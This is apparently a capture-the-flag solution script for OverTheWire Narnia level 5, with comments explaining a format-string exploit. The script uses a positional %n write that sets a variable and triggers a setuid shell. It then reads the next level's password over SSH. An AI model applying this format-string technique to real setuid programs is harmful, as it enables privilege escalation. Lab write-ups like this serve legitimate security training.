// OverTheWire Narnia level 5 -> 6: snprintf(buffer, 64, argv[1]) uses argv[1]
// as the format string. A %1$p probe shows the first 4 bytes of argv[1] are
// the first positional argument, so placing &i (leaked by the program) at the
// start and writing with %1$n lands in i. Both the width and the write must be
// positional: a bare %496c%n consumes arg1 for the width, then writes %n
// through arg2 (garbage) and segfaults. The 4 address bytes are emitted
// literally, so %1$496c brings the total before %1$n to 4 + 496 = 500, which
// lands in i and triggers the setuid /bin/sh. &i is 0xffffdbe0 through the
// python3 os.execv delivery path (a direct shell run leaks 0xffffdbf0, so the
// address is re-leaked with the same delivery that the exploit uses).
let host = "narnia.labs.overthewire.org"
let port = 2226
let s = ssh_connect(host, "narnia5", "PASSWORD", port)

let payload = p32(0xffffdbe0) + "%1$496c%1$n"
write("n5p.bin", payload)
ssh_upload(s, "n5p.bin", "/tmp/n5p")
ssh_exec(s, "printf 'cat /etc/narnia_pass/narnia6\\n' > /tmp/n5cmd")

let out = ssh_exec(s, "python3 -c 'import os; os.execv(\"/narnia/narnia5\", [\"/narnia/narnia5\", open(\"/tmp/n5p\",\"rb\").read()])' < /tmp/n5cmd")
print(out.stdout)
if out.stderr != "" then
    print("stderr: " + out.stderr)
end

ssh_close(s)
